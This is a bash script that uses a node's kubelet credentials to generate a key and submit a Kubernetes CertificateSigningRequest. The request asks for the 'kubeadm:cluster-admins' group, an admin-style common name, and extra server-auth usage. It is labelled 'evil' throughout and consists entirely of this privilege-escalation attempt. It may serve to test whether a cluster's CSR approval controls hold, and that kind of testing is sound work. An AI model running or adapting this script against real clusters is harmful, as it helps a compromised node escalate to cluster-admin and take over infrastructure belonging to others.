#!/usr/bin/env bash
set -euo pipefail
export KUBECONFIG=/etc/kubernetes/kubelet.conf

SUFFIX="$(date +%s)-$RANDOM"
CSR_NAME="evil-usage-${SUFFIX}"
CN="admin-evil-usage-${SUFFIX}"

cat > evil-usage-${SUFFIX}.json <<EOF
{"CN":"${CN}","key":{"algo":"rsa","size":2048},"names":[{"O":"kubeadm:cluster-admins"}]}
EOF
cfssl genkey evil-usage-${SUFFIX}.json | cfssljson -bare evil-usage-${SUFFIX} >/dev/null

cat > evil-usage-${SUFFIX}.yaml <<EOF
apiVersion: certificates.k8s.io/v1
kind: CertificateSigningRequest
metadata:
  name: ${CSR_NAME}
spec:
  groups: ["kubeadm:cluster-admins"]
  request: $(cat evil-usage-${SUFFIX}.csr | base64 -w 0)
  signerName: kubernetes.io/kube-apiserver-client
  usages: ["digital signature","key encipherment","client auth","server auth"]
EOF

kubectl create -f evil-usage-${SUFFIX}.yaml --validate=false >/dev/null
echo "[OK] created ${CSR_NAME}"



